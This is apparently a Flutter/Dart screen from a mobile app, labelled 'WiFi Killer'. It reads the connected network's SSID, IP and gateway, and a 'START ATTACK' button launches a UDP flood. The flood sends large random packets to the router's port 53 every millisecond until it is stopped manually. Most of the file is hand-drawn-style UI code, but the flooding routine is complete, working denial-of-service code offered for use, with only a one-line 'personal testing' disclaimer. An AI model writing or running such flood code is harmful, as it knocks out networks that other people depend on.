// wifi_internal.dart — HAND-DRAWN SKETCHBOOK EDITION
// ═══════════════════════════════════════════════════════════════════════════
// Redesain 1:1 dengan bahasa desain landing.dart (Hand-Drawn Clean Anime).
// Logika (baca info WiFi, permission, flood UDP ke router) tidak berubah.
// ═══════════════════════════════════════════════════════════════════════════
import 'dart:async';
import 'dart:io';
import 'dart:math';
import 'package:flutter/material.dart';
import 'package:network_info_plus/network_info_plus.dart';
import 'package:permission_handler/permission_handler.dart';

import 'sketchbook.dart';

class WifiKillerPage extends StatefulWidget {
  const WifiKillerPage({super.key});

  @override
  State<WifiKillerPage> createState() => _WifiKillerPageState();
}

class _WifiKillerPageState extends State<WifiKillerPage> {
  String ssid = "-";
  String ip = "-";
  String frequency = "-"; // Placeholder, not supported by network_info_plus
  String routerIp = "-";
  bool isKilling = false;
  Timer? _loopTimer;

  @override
  void initState() {
    super.initState();
    _loadWifiInfo();
  }

  Future<void> _loadWifiInfo() async {
    final info = NetworkInfo();

    // Request location permission
    final status = await Permission.locationWhenInUse.request();
    if (!status.isGranted) {
      _showAlert("Permission Denied",
          "Akses lokasi diperlukan untuk membaca info WiFi.");
      return;
    }

    try {
      final name = await info.getWifiName();
      final ipAddr = await info.getWifiIP();
      final gateway = await info.getWifiGatewayIP();

      setState(() {
        ssid = name ?? "-";
        ip = ipAddr ?? "-";
        routerIp = gateway ?? "-";
        frequency = "-"; // Not available in network_info_plus
      });
    } catch (e) {
      setState(() {
        ssid = ip = frequency = routerIp = "Error";
      });
    }
  }

  void _startFlood() {
    if (routerIp == "-" || routerIp == "Error") {
      _showAlert("Error", "Router IP tidak tersedia.");
      return;
    }

    setState(() => isKilling = true);
    _showAlert("Started", "WiFi Killer!\nStop Manually.");

    const targetPort = 53;
    final List<int> payload =
        List<int>.generate(65495, (_) => Random().nextInt(256));

    _loopTimer = Timer.periodic(Duration(milliseconds: 1), (_) async {
      try {
        for (int i = 0; i < 2; i++) {
          final socket = await RawDatagramSocket.bind(InternetAddress.anyIPv4, 0);
          for (int j = 0; j < 9; j++) {
            socket.send(payload, InternetAddress(routerIp), targetPort);
          }
          socket.close();
        }
      } catch (_) {}
    });
  }

  void _stopFlood() {
    if (mounted) setState(() => isKilling = false);
    _loopTimer?.cancel();
    _loopTimer = null;
    if (mounted) _showAlert("Stopped", "WiFi flood attack dihentikan.");
  }

  void _showAlert(String title, String message) {
    if (!mounted) return;
    showSketchDialog(
      context: context,
      child: Column(
        mainAxisSize: MainAxisSize.min,
        crossAxisAlignment: CrossAxisAlignment.stretch,
        children: [
          Text(title, style: skTitle(18)),
          const SizedBox(height: 10),
          Text(message, style: skBody(14, color: Sk.inkSoft, height: 1.45)),
          const SizedBox(height: 18),
          SketchButton(
            bg: Sk.yellow,
            label: 'OK',
            onTap: () => Navigator.pop(context),
          ),
        ],
      ),
    );
  }

  Widget _infoRow(String label, String value) {
    return Padding(
      padding: const EdgeInsets.symmetric(vertical: 5),
      child: Row(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          SizedBox(
            width: 96,
            child: Text(label,
                style: skMono(10.5, color: Sk.inkSoft, weight: FontWeight.w700)),
          ),
          Expanded(
            child: Text(
              value,
              style: skMono(12.5, weight: FontWeight.w700),
            ),
          ),
        ],
      ),
    );
  }

  @override
  void dispose() {
    // Hentikan timer tanpa memanggil setState/AlertDialog saat widget mati.
    _loopTimer?.cancel();
    _loopTimer = null;
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return SketchScaffold(
      title: 'WIFI INTERNAL',
      body: SingleChildScrollView(
        physics: const BouncingScrollPhysics(),
        padding: const EdgeInsets.fromLTRB(16, 16, 16, 32),
        child: Column(
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            // ─── HERO: JUDUL NETWORK ANALYSIS ─────────────────────────────
            SketchCard(
              padding: const EdgeInsets.all(18),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Row(
                    children: [
                      Container(
                        padding: const EdgeInsets.all(11),
                        decoration: ShapeDecoration(
                          color: Sk.blueSoft,
                          shape: SkBorder.pill(2.6),
                          shadows: const [
                            BoxShadow(color: Sk.ink, offset: Offset(2.5, 3)),
                          ],
                        ),
                        child: const Icon(
                          Icons.wifi_tethering_rounded,
                          color: Sk.ink,
                          size: 26,
                        ),
                      ),
                      const SizedBox(width: 13),
                      const Expanded(
                        child: Text(
                          'NETWORK ANALYSIS',
                          style: TextStyle(
                            fontFamily: 'PermanentMarker',
                            fontSize: 15,
                            color: Sk.ink,
                          ),
                        ),
                      ),
                    ],
                  ),
                  const SizedBox(height: 13),
                  Text(
                    'Feature ini mampu mematikan jaringan WiFi yang anda '
                    'sambung.\nGunakan hanya untuk testing pribadi.',
                    style: skBody(13.5, color: Sk.inkSoft, height: 1.45),
                  ),
                ],
              ),
            ),

            const SizedBox(height: 18),

            // ─── KARTU INFO JARINGAN ─────────────────────────────────────
            SketchCard(
              padding: const EdgeInsets.all(18),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Row(
                    children: [
                      const Icon(Icons.terminal_rounded, size: 16, color: Sk.inkSoft),
                      const SizedBox(width: 6),
                      Text('JARINGAN SAAT INI',
                          style: skMono(10,
                              color: Sk.inkSoft,
                              weight: FontWeight.w700,
                              spacing: 1.2)),
                    ],
                  ),
                  const SizedBox(height: 10),
                  _infoRow('SSID', ssid),
                  _infoRow('IP ADDRESS', ip),
                  _infoRow('FREQUENCY', '$frequency MHz'),
                  _infoRow('ROUTER IP', routerIp),
                ],
              ),
            ),

            const SizedBox(height: 34),

            // ─── TOMBOL START / STOP ATTACK ──────────────────────────────
            SketchButton(
              bg: isKilling ? Sk.yellow : Sk.coral,
              icon: isKilling
                  ? Icons.stop_circle_rounded
                  : Icons.wifi_off_rounded,
              textColor: isKilling ? Sk.ink : Sk.paperSolid,
              iconColor: isKilling ? Sk.ink : Sk.paperSolid,
              fontSize: 15,
              label: isKilling ? 'STOP ATTACK' : 'START ATTACK',
              onTap: isKilling ? _stopFlood : _startFlood,
            ),

            const SizedBox(height: 24),

            // ─── INDIKATOR SEDANG MENGIRIM PAKET ────────────────────────
            if (isKilling)
              Center(
                child: Column(
                  children: [
                    const SizedBox(
                      width: 26,
                      height: 26,
                      child: CircularProgressIndicator(
                        color: Sk.ink,
                        strokeWidth: 3,
                      ),
                    ),
                    const SizedBox(height: 12),
                    Text('Sending Packets...',
                        style: skMono(12, color: Sk.inkSoft)),
                  ],
                ),
              ),
          ],
        ),
      ),
    );
  }
}
